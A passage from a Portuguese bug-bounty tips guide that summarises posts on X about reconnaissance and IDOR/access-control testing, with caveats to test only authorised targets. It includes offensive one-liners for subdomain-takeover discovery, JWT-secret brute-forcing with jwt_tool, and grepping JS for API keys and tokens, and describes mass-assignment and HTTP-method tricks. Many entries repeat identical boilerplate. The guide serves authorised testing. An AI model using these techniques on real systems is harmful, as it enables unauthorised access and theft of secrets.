*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 681. Bug-Bounty Tip: Use subfinder + dnsx to detect potential subdomain takeover candidates with unresolvable recor

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@insecrez — 18/04/2025 — post](https://x.com/insecrez/status/1913172929480712373)

*Resumo fiel do post:* @insecrez: Bug-Bounty Tip: Use subfinder + dnsx to detect potential subdomain takeover candidates with unresolvable records (NXDOMAIN). subfinder -d target -silent | dnsx -a -resp | grep -i NXDOMAIN.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 693. Baixe os bundles JS e analise offline — mais fundo que grepar ao vivo atrás do WAF

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Análise ao vivo esbarra em rate/WAF; a cópia local permite grep/AST sem bater no origin. Distinta de 605/680 (ler JS no DevTools): o procedimento aqui é o download+host local como passo metodológico.

**Quando se aplica.** Alvos com WAF agressivo no path dos assets.

**Como validar em alvo autorizado ou laboratório.** 1) Liste as URLs dos bundles in-scope. 2) Baixe uma vez. 3) Analise local. 4) Só reteste no origin os EPs candidatos.

**Exemplo hipotético.** Hipótese: o grep local acha /api/v2/impersonate; um único GET autorizado confirma 403/200.

**Evidência e critério de sucesso.** A lista de EPs extraída e o request de confirmação.

**Armadilha e falso positivo.** Hospedar o bundle não autoriza atacar terceiros com secrets nele.

**Fonte no X.** [@0xRAYAN7 — 27/07/2025 — post](https://x.com/0xRAYAN7/status/1949406640698216454)

*Resumo fiel do post:* @0xRAYAN7: em vez de escanear JS ao vivo, baixe e hospede os bundles localmente — contorna WAF/detecção e permite análise offline mais profunda.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 697. UI mostra só add/delete? O JS pode esconder um edit — leia o bundle antes de “passar para a próxima feature”

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** A UI é um submenu do cliente. Features “mortas” ou beta ficam no JS e carregam AuthZ incompleta. Distinta de 605 (inventário amplo de flags/EPs): aqui o foco é a feature irmã (edit) da que a UI expõe (add/delete).

**Quando se aplica.** CRUD parcial na UI (só create/delete, só list/create).

**Como validar em alvo autorizado ou laboratório.** 1) Anote os verbos da UI. 2) Grep no JS por edit/update/patch do mesmo recurso. 3) Chame o EP achado com objeto seu. 4) Só então teste AuthZ A/B.

**Exemplo hipotético.** Hipótese: a UI só tem Add/Delete Address; o JS cita PUT /addresses/{id}; o PUT da conta B com token A altera o endereço B.

**Evidência e critério de sucesso.** O trecho JS e o PUT autorizado.

**Armadilha e falso positivo.** EP no JS 404 não é finding. AuthZ quebrada sim.

**Fonte no X.** [@zseano — 15/04/2021 — post](https://x.com/zseano/status/1382770646619422730)

*Resumo fiel do post:* @zseano: na abordagem manual, em /manage-address você vê add e delete e testa só isso; mas no JS pode haver um edit feature que a UI não mostra.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 700. Mapa rápido de e-commerce: IDOR de customer info, IDOR de payment info, stored XSS em address/nome/review, sandbox CC

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Em e-commerce, quatro famílias cobrem boa parte do mapa inicial: dois IDORs de PII/pagamento, XSS stored nos campos de perfil/review, e abuso de sandbox/free-item. Distinta de tip genérica de IDOR: é um checklist de famílias para um domínio (loja), na ordem que o autor lista.

**Quando se aplica.** Alvos de loja/marketplace no escopo.

**Como validar em alvo autorizado ou laboratório.** 1) Contas A/B. 2) IDOR de perfil/pedido. 3) IDOR de payment method token. 4) XSS stored em address/nome/review com canário. 5) Sandbox CC / free item só se a policy permitir. 6) Evidência mínima.

**Exemplo hipotético.** Hipótese: /payments/B devolve last4 do cartão B; a review aceita <i>canario</i>.

**Evidência e critério de sucesso.** Os dois IDORs e o canário XSS, PII redigida.

**Armadilha e falso positivo.** Não abuse de cartão real. Sandbox only.

**Fonte no X.** [@zseano — 17/02/2020 — post](https://x.com/zseano/status/1229406689939554305)

*Resumo fiel do post:* @zseano (reply @intigriti): acesso a customer info (via IDOR); payment info de outro customer (via IDOR); stored XSS em algum lugar (address book, name, review); sandbox CC sem filtro / free items — e a lista segue.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Controle de acesso e IDOR

### 602. IDOR não é trocar um ID — teste a fronteira de autorização (read/edit/delete, user→admin, export)

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** Um único GET com id trocado subestima o AuthZ. A fronteira inclui verbo, papel e canal (export). Distinta de 029/471 (troca de ID no GET): o leitor percorre uma matriz de fronteiras, não um único oráculo.

**Quando se aplica.** Quando já há um objeto seu e um da conta B no mesmo tipo.

**Como validar em alvo autorizado ou laboratório.** 1) Contas A/B. 2) Matriz: read/edit/delete × objeto A/B × papel user. 3) Inclua export/download. 4) Pare no primeiro bypass. 5) Reverta escritas.

**Exemplo hipotético.** Hipótese: GET /docs/B 403, mas DELETE /docs/B 204 com token A.

**Evidência e critério de sucesso.** A matriz verbo×objeto e a resposta do bypass.

**Armadilha e falso positivo.** Não delete objeto real de terceiros. Use só o que você criou na conta B.

**Fonte no X.** [@NitinGavhane_ — 25/08/2026 — post](https://x.com/NitinGavhane_/status/2092203073586540731)

*Resumo fiel do post:* @NitinGavhane_ (Day 2/999): não teste IDOR com só um object ID; teste a fronteira — seu ID→outro, user→admin, read→edit→delete, EPs ocultos, export/download.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 606. v1 ≠ v2: compare AuthN/AuthZ/métodos/params/campos/rate-limit entre versões da API

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** Versões convivem com stacks de AuthZ diferentes. O diff entre v1 e v2 é o teste. Distinta de 548/549 (v1/v2 Rate/AuthN/AuthZ já citadas): aqui o leitor monta uma matriz completa de controles, não só um eixo.

**Quando se aplica.** Quando o mapa mostra /api/v1 e /api/v2 (ou mobile) para o mesmo recurso.

**Como validar em alvo autorizado ou laboratório.** 1) Pegue um EP sensível em v1. 2) Mirror em v2. 3) Compare AuthN, AuthZ A/B, métodos, campos. 4) Relate só o gap.

**Exemplo hipotético.** Hipótese: v2 exige Bearer; v1 do mesmo path aceita cookie de sessão antiga e devolve PII.

**Evidência e critério de sucesso.** Tabela v1×v2 e o request do gap.

**Armadilha e falso positivo.** 404 em v2 não é finding. Gap de AuthZ sim.

**Fonte no X.** [@NitinGavhane_ — 28/08/2026 — post](https://x.com/NitinGavhane_/status/2093423082950238702)

*Resumo fiel do post:* @NitinGavhane_ (Day 7/999): ao achar /api/v1/, não assuma que /api/v2/ tem os mesmos controles — compare autenticação, autorização, métodos, params, campos, rate limits, erros.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 620. Test privilege escalation through role-based access control (RBAC). Don't assume the UI is the authorization l

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 24/09/2026 — post](https://x.com/NitinGavhane_/status/2103002022438146305)

*Resumo fiel do post:* @NitinGavhane_: Day 32/999 — Test privilege escalation through role-based access control (RBAC). Don't assume the UI is the authorization layer. Create authorized test accounts with different roles: User -> Manager -> Admin. Then compar…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 623. Test API filtering for authorization bypasses. A filter parameter can become an unexpected data-access control

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 01/10/2026 — post](https://x.com/NitinGavhane_/status/2105496347512348727)

*Resumo fiel do post:* @NitinGavhane_: Day 39/999 — Test API filtering for authorization bypasses. A filter parameter can become an unexpected data-access control. Check: user_id/account_id filters, organization or tenant filters, status-based filters, hidden…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 625. Test API field-level authorization. An endpoint may correctly authorize the object but still expose or modify 

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 03/10/2026 — post](https://x.com/NitinGavhane_/status/2106221995830706528)

*Resumo fiel do post:* @NitinGavhane_: Day 41/999 — Test API field-level authorization. An endpoint may correctly authorize the object but still expose or modify sensitive fields. Check: profile data, internal IDs, billing information, security settings, admi…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 626. Test API export functionality for authorization flaws. Export features often process large datasets and may us

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 05/10/2026 — post](https://x.com/NitinGavhane_/status/2106979491117781365)

*Resumo fiel do post:* @NitinGavhane_: Day 43/999 — Test API export functionality for authorization flaws. Export features often process large datasets and may use separate backend logic. Check: CSV/JSON exports, report generation, date-range parameters, user…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 627. Test notification endpoints for authorization flaws. Notifications can reveal sensitive information even when 

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 06/10/2026 — post](https://x.com/NitinGavhane_/status/2107328795732815928)

*Resumo fiel do post:* @NitinGavhane_: Day 44/999 — Test notification endpoints for authorization flaws. Notifications can reveal sensitive information even when the main application is protected. Check: notification IDs, recipient/user IDs, unread/read endpo…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 628. Test API search endpoints for authorization bypasses. Search functionality can become a hidden data-access lay

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 08/10/2026 — post](https://x.com/NitinGavhane_/status/2108080475529248906)

*Resumo fiel do post:* @NitinGavhane_: Day 45/999 — Test API search endpoints for authorization bypasses. Search functionality can become a hidden data-access layer. Check: search by email, username or name, object IDs, organization names, internal references…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 635. BFLA no que o endpoint ACEITA: em PATCH/PUT mande campos que a UI nunca expõe (role, tenant_id, is_admin)

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** Function-level AuthZ falha na escrita de campos privilegiados. A UI omite; a API bind-a no model. Distinta de 624 (mass assignment Nitin): o enquadramento aqui é BFLA (função/privilegio), com foco explícito no que se aceita vs o que se devolve.

**Quando se aplica.** Endpoints PATCH/PUT de perfil/org.

**Como validar em alvo autorizado ou laboratório.** 1) Diff do body da UI vs OpenAPI/JS. 2) Adicione um campo privilegiado inofensivo na sua conta. 3) Se persistir, prove e reverta. 4) Não escale tenant alheio.

**Exemplo hipotético.** Hipótese: PATCH /me com is_admin=true grava e o GET seguinte mostra is_admin true na sua conta de teste.

**Evidência e critério de sucesso.** Request/response antes e depois + revert.

**Armadilha e falso positivo.** Mass assignment em conta alheia sem AuthZ é BOLA+BFLA — documente os dois eixos.

**Fonte no X.** [@whotfbunny — 16/07/2026 — post](https://x.com/whotfbunny/status/2077633781150961797)

*Resumo fiel do post:* @whotfbunny: os melhores BFLA não estão no que o EP devolve — estão no que aceita. Em PATCH/PUT, adicione campos que a UI não expõe: role, tenant_id, is_admin, permissions.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 639. Where I usually find IDOR (BOLA) in apps, is in features that allow extracting data as files. * "download_repo

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@InonShkedy — 24/07/2021 — post](https://x.com/InonShkedy/status/1418930621473345542)

*Resumo fiel do post:* @InonShkedy: -TIP 24/31- Where I usually find IDOR (BOLA) in apps, is in features that allow extracting data as files. * "download_report/org_id=11" * "my_activity_as_pdf?user_id=22" These are often developed by different teams that…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 644. Before a pentest, I always: 1. Use the app as a regular user to understand the BL 2. Create 2 users 3. Map all

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@InonShkedy — 29/07/2021 — post](https://x.com/InonShkedy/status/1420769080861249537)

*Resumo fiel do post:* @InonShkedy: -TIP 29/31- Before a pentest, I always: 1. Use the app as a regular user to understand the BL 2. Create 2 users 3. Map all features allowing interaction between users (Inbox,invites,co-riders); these are usually a good p…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 649. 3/3 * Common session labels: -- Session ID Cookies -- Authorization header -- API Key * Cookies starting with 

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@InonShkedy — 25/06/2023 — post](https://x.com/InonShkedy/status/1672969546209034244)

*Resumo fiel do post:* @InonShkedy: 3/3 * Common session labels: -- Session ID Cookies -- Authorization header -- API Key * Cookies starting with "_" can't be session labels (99% of cases) * In some rare cases, session label would be a combination of 2 coo…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 660. IDOR às vezes aparece só trocando o método HTTP (GET→POST/PUT/DELETE) no mesmo path

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** AuthZ amarrada ao verbo da UI deixa o mesmo path aberto noutro método. Distinta de 660-adj 609/method matrix ampla: aqui o primeiro teste é um único path sensível com troca de método e o mesmo id.

**Quando se aplica.** Quando GET parece protegido.

**Como validar em alvo autorizado ou laboratório.** 1) Pegue um GET com id. 2) Repita como POST/PUT/PATCH/DELETE com o id da conta B. 3) Contas suas. 4) Reverta.

**Exemplo hipotético.** Hipótese: GET /invoices/B 403; DELETE /invoices/B 204 com token A.

**Evidência e critério de sucesso.** Os dois métodos e as respostas.

**Armadilha e falso positivo.** Não delete recurso alheio real.

**Fonte no X.** [@intigriti — 28/08/2024 — post](https://x.com/intigriti/status/1828720433744503283)

*Resumo fiel do post:* @intigriti: às vezes você acha IDOR simplesmente mudando o método do request.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 682. Bug-Bounty Tip: Check for Weak JWT Secrets. python3 jwt_tool.py -t <jwt> -C -d rockyou.txt. Use jwt_tool to br

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@insecrez — 22/04/2025 — post](https://x.com/insecrez/status/1914627745302093938)

*Resumo fiel do post:* @insecrez: Bug-Bounty Tip: Check for Weak JWT Secrets. python3 jwt_tool.py -t <jwt> -C -d rockyou.txt. Use jwt_tool to brute-force weak signing secrets - can result in privilege escalation.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 683. Hunt for BFLA in GraphQL Mutations, Not Just REST

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@whotfbunny — 19/07/2026 — post](https://x.com/whotfbunny/status/2078934192474452469)

*Resumo fiel do post:* @whotfbunny: Advanced Bug Bounty Tip: Hunt for BFLA in GraphQL Mutations, Not Just REST  Most hunters focus on REST endpoints for Broken Function-Level Authorization (BFLA) and stop there.  Meanwhile, GraphQL mutations often expose p…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 686. Bug-Bounty Tip for new hunters

**Categoria:** Controle de acesso e IDOR

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@insecrez — 20/04/2025 — post](https://x.com/insecrez/status/1913902966001516592)

*Resumo fiel do post:* @insecrez: Bug-Bounty Tip for new hunters  Expose Secrets in JS  for url in $(cat js-urls.txt); do curl -s $url | grep -E -i "api_key|secret|token|apikey|auth" done  Look for hardcoded API keys, JWTs, tokens — possible full account…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 687. X-HTTP-Method-Override: PUT — alguns gateways honram o override e transformam um 403 de POST em escrita

**Categoria:** Controle de acesso e IDOR

